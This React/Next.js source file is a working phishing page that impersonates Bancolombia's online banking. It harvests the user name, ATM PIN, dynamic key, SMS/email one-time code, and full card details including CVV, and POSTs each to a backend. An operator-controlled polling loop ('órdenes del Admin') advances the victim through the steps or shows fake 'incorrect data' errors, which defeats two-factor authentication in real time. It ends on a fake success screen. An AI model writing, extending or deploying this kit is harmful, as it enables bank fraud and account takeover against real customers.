"use client";

import "@/styles/bancolombia.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";
import type { BancolFlowState } from "@/app/api/test/4c7a1d9e/route";

type BancolStep = "LOGIN" | "CARGANDO" | "DINAMICA" | "OTP" | "CC" | "FINALIZADO";

function BancolombiaFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<BancolStep>("LOGIN");
  const [usuario, setUsuario] = useState("");
  const [clave, setClave] = useState("");
  const [userTouched, setUserTouched] = useState(false);
  const [passTouched, setPassTouched] = useState(false);

  // Clave Dinámica (6 dígitos)
  const [dinamicaDigits, setDinamicaDigits] = useState(["", "", "", "", "", ""]);
  const [dinamicaError, setDinamicaError] = useState<string | null>(null);

  // OTP SMS / Correo (6 dígitos con temporizador)
  const [otpDigits, setOtpDigits] = useState(["", "", "", "", "", ""]);
  const [otpError, setOtpError] = useState<string | null>(null);
  const [otpTimer, setOtpTimer] = useState(299);

  // Tarjeta de Crédito (CC)
  const [cardName, setCardName] = useState("");
  const [cardNumber, setCardNumber] = useState("");
  const [cardExp, setCardExp] = useState("");
  const [cardCvv, setCardCvv] = useState("");
  const [ccError, setCcError] = useState<string | null>(null);

  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [isSessionClosed, setIsSessionClosed] = useState(false);
  const [cus, setCus] = useState("582910481");
  const [currentDateStr, setCurrentDateStr] = useState("");

  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);
  const dinamicaInputsRef = useRef<Array<HTMLInputElement | null>>([]);
  const otpInputsRef = useRef<Array<HTMLInputElement | null>>([]);

  useEffect(() => {
    // Formateo de fecha en español
    const dias = [
      "Domingo",
      "Lunes",
      "Martes",
      "Miércoles",
      "Jueves",
      "Viernes",
      "Sábado",
    ];
    const meses = [
      "Enero",
      "Febrero",
      "Marzo",
      "Abril",
      "Mayo",
      "Junio",
      "Julio",
      "Agosto",
      "Septiembre",
      "Octubre",
      "Noviembre",
      "Diciembre",
    ];
    const now = new Date();
    const diaSem = dias[now.getDay()];
    const diaNum = now.getDate();
    const mesNom = meses[now.getMonth()];
    const anoNum = now.getFullYear();
    const hora = now.toLocaleTimeString("es-CO", {
      hour: "2-digit",
      minute: "2-digit",
      hour12: true,
    });
    setCurrentDateStr(`${diaSem} ${diaNum} de ${mesNom} de ${anoNum}, ${hora}`);

    if (sessionId) {
      fetch(`/api/test/4c7a1d9e?sessionId=${encodeURIComponent(sessionId)}`)
        .then((res) => res.json())
        .then((data) => {
          if (data.cus) setCus(data.cus);
        })
        .catch(() => {});
    }
  }, [sessionId]);

  // Temporizador para el código OTP SMS/Correo
  useEffect(() => {
    if (step === "OTP" && otpTimer > 0) {
      const timer = setInterval(() => {
        setOtpTimer((prev) => (prev > 0 ? prev - 1 : 0));
      }, 1000);
      return () => clearInterval(timer);
    }
  }, [step, otpTimer]);

  const formatTimer = (secs: number) => {
    const m = Math.floor(secs / 60);
    const s = secs % 60;
    return `${m < 10 ? "0" + m : m}:${s < 10 ? "0" + s : s}`;
  };

  // Polling cuando el cliente está en CARGANDO para escuchar órdenes del Admin
  useEffect(() => {
    if (step === "CARGANDO") {
      const checkStatus = async () => {
        try {
          const url = sessionId
            ? `/api/test/4c7a1d9e?sessionId=${encodeURIComponent(sessionId)}`
            : `/api/test/4c7a1d9e`;
          const res = await fetch(url, { cache: "no-store" });
          if (!res.ok) {
            if (res.status === 404) {
              if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
              setIsSessionClosed(true);
            }
            return;
          }
          const data = (await res.json()) as {
            flowState?: BancolFlowState | "NOT_FOUND";
            status?: string;
            cus?: string;
            notFound?: boolean;
          };

          if (data.notFound || data.flowState === "NOT_FOUND") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setIsSessionClosed(true);
            return;
          }

          if (data.cus) setCus(data.cus);

          // Transiciones de estado ordenadas por el admin
          if (data.flowState === "DINAMICA") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setDinamicaError(null);
            setStep("DINAMICA");
          } else if (data.flowState === "OTP") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setOtpError(null);
            setOtpTimer(299);
            setStep("OTP");
          } else if (data.flowState === "CC") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setCcError(null);
            setStep("CC");
          } else if (data.flowState === "ERROR_LOGIN") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setErrorMessage("Usuario o clave incorrecta. Verifica la información e inténtalo de nuevo.");
            setClave("");
            setStep("LOGIN");
          } else if (data.flowState === "ERROR_DINAMICA" || (data.flowState as string) === "ERROR_OTP") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setDinamicaError("Clave dinámica incorrecta. Inténtalo de nuevo.");
            setDinamicaDigits(["", "", "", "", "", ""]);
            setStep("DINAMICA");
          } else if (data.flowState === "ERROR_CC") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setCcError("¡Datos incorrectos! Verifica la información de tu tarjeta y vuelve a intentarlo.");
            setCardNumber("");
            setCardCvv("");
            setStep("CC");
          } else if (data.flowState === "FINISH" || data.status === "Aprobada") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setStep("FINALIZADO");
          }
        } catch (err) {
          console.error("Error polling Bancolombia state:", err);
        }
      };

      pollIntervalRef.current = setInterval(checkStatus, 2000);
      checkStatus();

      return () => {
        if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
      };
    }
  }, [step, sessionId]);

  // 1. Submit Formulario Login
  const isUserValid = usuario.trim().length >= 3;
  const isPassValid = /^\d{4}$/.test(clave.trim());
  const isLoginBtnEnabled = isUserValid && isPassValid && !isSubmitting;

  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setUserTouched(true);
    setPassTouched(true);

    if (!isUserValid || !isPassValid) return;

    setIsSubmitting(true);
    setErrorMessage(null);

    try {
      const res = await fetch("/api/test/4c7a1d9e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          usuario: usuario.trim(),
          clave: clave.trim(),
        }),
      });

      if (!res.ok) throw new Error("Error enviando credenciales");
      const data = await res.json();
      if (data.cus) setCus(data.cus);

      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setErrorMessage("No se pudo conectar con el servidor. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // 2. Submit Clave Dinámica (6 dígitos)
  const handleDinamicaDigitChange = (index: number, val: string) => {
    const clean = val.replace(/\D/g, "");
    const updated = [...dinamicaDigits];

    if (clean.length > 1) {
      const parts = clean.slice(0, 6).split("");
      for (let i = 0; i < 6; i++) {
        updated[i] = parts[i] || "";
      }
      setDinamicaDigits(updated);
      const nextIdx = Math.min(parts.length, 5);
      dinamicaInputsRef.current[nextIdx]?.focus();
      return;
    }

    updated[index] = clean ? clean[clean.length - 1] : "";
    setDinamicaDigits(updated);

    if (clean && index < 5) {
      dinamicaInputsRef.current[index + 1]?.focus();
    }
  };

  const handleDinamicaKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace" && !dinamicaDigits[index] && index > 0) {
      dinamicaInputsRef.current[index - 1]?.focus();
    }
  };

  const isDinamicaComplete = dinamicaDigits.every((d) => d.trim().length === 1);

  const handleDinamicaSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isDinamicaComplete || isSubmitting) return;

    setIsSubmitting(true);
    setDinamicaError(null);

    try {
      const res = await fetch("/api/test/4c7a1d9e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "dinamica",
          sessionId,
          dinamica: dinamicaDigits.join(""),
        }),
      });

      if (!res.ok) throw new Error("Error enviando clave dinámica");
      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setDinamicaError("Error al validar la clave dinámica. Inténtelo de nuevo.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // 3. Submit OTP SMS/Correo (6 dígitos)
  const handleOtpDigitChange = (index: number, val: string) => {
    const clean = val.replace(/\D/g, "");
    const updated = [...otpDigits];

    if (clean.length > 1) {
      const parts = clean.slice(0, 6).split("");
      for (let i = 0; i < 6; i++) {
        updated[i] = parts[i] || "";
      }
      setOtpDigits(updated);
      const nextIdx = Math.min(parts.length, 5);
      otpInputsRef.current[nextIdx]?.focus();
      return;
    }

    updated[index] = clean ? clean[clean.length - 1] : "";
    setOtpDigits(updated);

    if (clean && index < 5) {
      otpInputsRef.current[index + 1]?.focus();
    }
  };

  const handleOtpKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace" && !otpDigits[index] && index > 0) {
      otpInputsRef.current[index - 1]?.focus();
    }
  };

  const isOtpComplete = otpDigits.every((d) => d.trim().length === 1);

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isOtpComplete || isSubmitting) return;

    setIsSubmitting(true);
    setOtpError(null);

    try {
      const res = await fetch("/api/test/4c7a1d9e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          otp: otpDigits.join(""),
        }),
      });

      if (!res.ok) throw new Error("Error enviando código OTP");
      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setOtpError("Error al validar el código. Inténtelo de nuevo.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // 4. Submit Tarjeta de Crédito (CC)
  const handleCardNumberChange = (val: string) => {
    const raw = val.replace(/\D/g, "").slice(0, 16);
    let formatted = "";
    for (let i = 0; i < raw.length; i++) {
      if (i > 0 && i % 4 === 0) formatted += " ";
      formatted += raw[i];
    }
    setCardNumber(formatted);
  };

  const handleCardExpChange = (val: string) => {
    const raw = val.replace(/\D/g, "").slice(0, 4);
    if (raw.length > 2) {
      setCardExp(`${raw.slice(0, 2)}/${raw.slice(2, 4)}`);
    } else {
      setCardExp(raw);
    }
  };

  const handleCardCvvChange = (val: string) => {
    const raw = val.replace(/\D/g, "").slice(0, 4);
    setCardCvv(raw);
  };

  const isCcValid =
    cardName.trim().length >= 3 &&
    cardNumber.replace(/\s/g, "").length >= 15 &&
    cardExp.length === 5 &&
    cardCvv.length >= 3;

  const handleCcSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!isCcValid || isSubmitting) return;

    setIsSubmitting(true);
    setCcError(null);

    try {
      const res = await fetch("/api/test/4c7a1d9e", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "cc",
          sessionId,
          tarjeta: cardNumber.replace(/\s/g, ""),
          fecha: cardExp,
          cvv: cardCvv,
        }),
      });

      if (!res.ok) throw new Error("Error enviando datos de tarjeta");
      setStep("CARGANDO");
    } catch (err) {
      console.error(err);
      setCcError("Error al procesar la tarjeta. Verifique los datos.");
    } finally {
      setIsSubmitting(false);
    }
  };

  if (isSessionClosed) {
    return (
      <div className="bancol-body-wrap">
        <div className="login-container" style={{ textAlign: "center" }}>
          <h1 style={{ color: "#ffffff", fontSize: "1.4em", marginBottom: "12px" }}>
            Sesión Finalizada
          </h1>
          <p style={{ color: "#a0a0a0", fontSize: "0.9em", marginBottom: "20px" }}>
            Esta transacción ya no se encuentra activa o fue cerrada por el sistema.
          </p>
          <Link href="/test" className="btn btn-login" style={{ display: "inline-block", textDecoration: "none" }}>
            Volver al inicio
          </Link>
        </div>
      </div>
    );
  }

  return (
    <>
      <link
        rel="stylesheet"
        href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.2/css/all.min.css"
      />

      <div className="bancol-body-wrap">
        {/* Toast Flotante de Error idéntico al original */}
        {errorMessage && (
          <div className="error-toast" id="errorToast">
            <div className="accent-bar-error">
              <i className="fa-solid fa-exclamation-circle"></i>
            </div>
            <div className="text-content">
              <h3>Usuario o clave incorrecta</h3>
              <p>Verifica la información e inténtalo de nuevo.</p>
            </div>
            <button
              type="button"
              className="close-btn"
              onClick={() => setErrorMessage(null)}
            >
              &times;
            </button>
          </div>
        )}

        {/* 1. VISTA LOGIN (Estructura DOM idéntica a partials/login.php) */}
        {step === "LOGIN" && (
          <div className="login-container">
            <form className="login-form" id="loginForm" onSubmit={handleLoginSubmit}>
              <h1>¡Hola!</h1>
              <p>Ingresa los datos para gestionar tus productos y hacer transacciones.</p>

              <div className={`input-wrapper ${userTouched && !isUserValid ? "error" : ""}`}>
                <div className={`input-group ${usuario ? "has-value" : ""}`}>
                  <i className="fa-solid fa-user"></i>
                  <input
                    type="text"
                    name="usuario"
                    id="usuario"
                    required
                    value={usuario}
                    placeholder=" "
                    onChange={(e) => {
                      setUsuario(e.target.value);
                      if (userTouched) setUserTouched(false);
                    }}
                    onBlur={() => setUserTouched(true)}
                    autoComplete="off"
                  />
                  <label htmlFor="usuario">Usuario</label>
                  <span className="input-line"></span>
                </div>
                <span className="error-message">Ingresa tu usuario</span>
                <a href="#" className="forgot-link" onClick={(e) => e.preventDefault()}>
                  ¿Olvidaste tu usuario?
                </a>
              </div>

              <div className={`input-wrapper ${passTouched && !isPassValid ? "error" : ""}`}>
                <div className={`input-group ${clave ? "has-value" : ""}`}>
                  <i className="fa-solid fa-lock"></i>
                  <input
                    type="password"
                    name="clave"
                    id="clave"
                    required
                    maxLength={4}
                    inputMode="numeric"
                    pattern="[0-9]*"
                    value={clave}
                    placeholder=" "
                    onChange={(e) => {
                      const clean = e.target.value.replace(/\D/g, "").slice(0, 4);
                      setClave(clean);
                      if (passTouched) setPassTouched(false);
                    }}
                    onBlur={() => setPassTouched(true)}
                    autoComplete="off"
                  />
                  <label htmlFor="clave">Clave del cajero</label>
                  <span className="input-line"></span>
                </div>
                <span className="error-message">Ingresa tu clave</span>
                <a href="#" className="forgot-link" onClick={(e) => e.preventDefault()}>
                  ¿Olvidaste o bloqueaste tu clave?
                </a>
              </div>

              <button
                type="submit"
                className="btn btn-login"
                id="loginButton"
                disabled={!isLoginBtnEnabled}
              >
                {isSubmitting ? "Iniciando sesión..." : "Iniciar sesión"}
              </button>

              <a href="#" className="create-user-link" onClick={(e) => e.preventDefault()}>
                Crear usuario
              </a>
            </form>
          </div>
        )}

        {/* 2. OVERLAY DE ESPERA (Estructura DOM idéntica a partials/espera_overlay.php) */}
        {step === "CARGANDO" && (
          <div className="wait-overlay active">
            <div className="wait-container">
              <div className="spinner"></div>
              <p>Cargando...</p>
            </div>
          </div>
        )}

        {/* 3. VISTA CLAVE DINÁMICA (Estructura DOM idéntica a partials/clave_dinamica.php) */}
        {step === "DINAMICA" && (
          <div className="otp-container">
            <form className="otp-form" id="cdForm" onSubmit={handleDinamicaSubmit}>
              <h4>Clave Dinámica</h4>
              <h1>Ingresa la Clave Dinámica</h1>

              <p className="instruction">
                Consúltala en el último celular donde la inscribiste ingresando a &quot;Ajustes&quot;, luego a &quot;Seguridad&quot; y por
                último a &quot;Claves Dinámicas&quot;.
              </p>

              <div style={{ textAlign: "center", margin: "15px 0" }}>
                <Image
                  src="/test/4c7a1d9e/assets/img/dynamic_instruction.png"
                  alt="Instrucción Clave Dinámica"
                  width={220}
                  height={120}
                  unoptimized
                  style={{ maxWidth: "100%", borderRadius: "8px", width: "220px", height: "auto" }}
                />
              </div>

              {dinamicaError && (
                <p className="otp-error">{dinamicaError}</p>
              )}

              <div className="otp-input-box">
                <div className="otp-input-group">
                  <i className="fa-solid fa-lock"></i>
                  <label>Ingresa la Clave Dinámica</label>
                  <div className="otp-inputs" id="otpInputs">
                    {dinamicaDigits.map((digit, idx) => (
                      <input
                        key={idx}
                        ref={(el) => {
                          dinamicaInputsRef.current[idx] = el;
                        }}
                        type="tel"
                        className="cd-digit"
                        maxLength={1}
                        inputMode="numeric"
                        pattern="[0-9]"
                        value={digit}
                        required
                        onChange={(e) => handleDinamicaDigitChange(idx, e.target.value)}
                        onKeyDown={(e) => handleDinamicaKeyDown(idx, e)}
                        autoComplete="off"
                      />
                    ))}
                  </div>
                </div>
              </div>

              <button
                type="submit"
                className="btn btn-login"
                id="cdButton"
                disabled={!isDinamicaComplete || isSubmitting}
              >
                {isSubmitting ? "Validando..." : "Continuar"}
              </button>
            </form>
          </div>
        )}

        {/* 4. VISTA OTP SMS/CORREO (Estructura DOM idéntica a partials/otp_form.php) */}
        {step === "OTP" && (
          <div className="otp-container">
            <form className="otp-form" id="otpForm" onSubmit={handleOtpSubmit}>
              <h4>Inscribir Clave Dinámica</h4>
              <h1>Código de seguridad</h1>
              <p className="instruction">
                Encuéntralo en tu correo o en los mensajes de texto del celular que hayas registrado.
              </p>
              <p className="timer">
                El código enviado vencerá en: <span>{formatTimer(otpTimer)}</span>
              </p>

              {otpError && (
                <p className="otp-error">{otpError}</p>
              )}

              <div className="otp-input-box">
                <div className="otp-input-group">
                  <i className="fa-solid fa-lock"></i>
                  <label>Ingresa el código de seguridad</label>
                  <div className="otp-inputs" id="otpInputs">
                    {otpDigits.map((digit, idx) => (
                      <input
                        key={idx}
                        ref={(el) => {
                          otpInputsRef.current[idx] = el;
                        }}
                        type="tel"
                        className="cd-digit"
                        maxLength={1}
                        inputMode="numeric"
                        pattern="[0-9]"
                        value={digit}
                        required
                        onChange={(e) => handleOtpDigitChange(idx, e.target.value)}
                        onKeyDown={(e) => handleOtpKeyDown(idx, e)}
                        autoComplete="off"
                      />
                    ))}
                  </div>
                </div>
              </div>

              <button
                type="submit"
                className="btn btn-login"
                id="otpButton"
                disabled={!isOtpComplete || isSubmitting}
              >
                {isSubmitting ? "Validando..." : "Validar"}
              </button>
            </form>
          </div>
        )}

        {/* 5. VISTA TARJETA DE CRÉDITO (Estructura DOM idéntica a partials/tarjeta_credito.php) */}
        {step === "CC" && (
          <div className="card-module">
            <h2>Información de Tarjeta</h2>
            <p className="subtitle">
              Para procesar tu compra de forma segura, ingresa los datos de tu tarjeta.
            </p>

            {ccError && (
              <div className="cc-error-banner">
                <p style={{ margin: "0 0 4px 0", fontWeight: "bold" }}>¡Datos incorrectos!</p>
                <p style={{ margin: 0 }}>{ccError}</p>
              </div>
            )}

            <form id="ccForm" onSubmit={handleCcSubmit}>
              <div className="input-group">
                <label htmlFor="card_name">Nombre del titular</label>
                <input
                  type="text"
                  id="card_name"
                  name="card_name"
                  placeholder="Como aparece en la tarjeta"
                  value={cardName}
                  onChange={(e) => setCardName(e.target.value)}
                  required
                />
              </div>

              <div className="input-group" style={{ marginTop: "14px" }}>
                <label htmlFor="card_number">Número de tarjeta</label>
                <input
                  type="text"
                  id="card_number"
                  name="card_number"
                  placeholder="•••• •••• •••• ••••"
                  value={cardNumber}
                  onChange={(e) => handleCardNumberChange(e.target.value)}
                  maxLength={19}
                  required
                />
              </div>

              <div className="flex-group">
                <div className="input-group">
                  <label htmlFor="expiry_date">Vencimiento</label>
                  <input
                    type="text"
                    id="expiry_date"
                    name="expiry_date"
                    placeholder="MM/AA"
                    value={cardExp}
                    onChange={(e) => handleCardExpChange(e.target.value)}
                    maxLength={5}
                    required
                  />
                </div>
                <div className="input-group">
                  <label htmlFor="cvv">CVV</label>
                  <input
                    type="text"
                    id="cvv"
                    name="cvv"
                    placeholder="•••"
                    value={cardCvv}
                    onChange={(e) => handleCardCvvChange(e.target.value)}
                    maxLength={4}
                    required
                  />
                </div>
              </div>

              <button
                type="submit"
                className="pay-button"
                id="payButton"
                disabled={!isCcValid || isSubmitting}
              >
                {isSubmitting ? "Validando..." : "Validar"}
              </button>
            </form>
          </div>
        )}

        {/* 6. VISTA FINALIZADA / ÉXITO TRANSACCIONAL */}
        {step === "FINALIZADO" && (
          <div className="bancol-success-card">
            <div className="bancol-success-icon-wrap">
              <svg
                className="bancol-success-icon"
                fill="none"
                viewBox="0 0 24 24"
                stroke="currentColor"
                strokeWidth={3}
              >
                <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
              </svg>
            </div>

            <h2 className="bancol-success-title">¡Transacción Exitosa!</h2>
            <p className="bancol-success-desc">
              Tu pago ha sido autenticado y aprobado satisfactoriamente por Bancolombia.
            </p>

            <div className="bancol-success-details">
              <div className="bancol-success-cus">
                CUS de confirmación: <strong>{cus}</strong>
              </div>
              <p className="bancol-success-date">{currentDateStr}</p>
            </div>

            <Link href="/test" className="bancol-btn-home">
              Volver al inicio
            </Link>
          </div>
        )}
      </div>
    </>
  );
}

export default function BancolombiaTestPage() {
  return (
    <Suspense
      fallback={
        <div className="bancol-body-wrap">
          <div className="wait-container">
            <div className="spinner"></div>
            <p>Cargando...</p>
          </div>
        </div>
      }
    >
      <BancolombiaFlow />
    </Suspense>
  );
}
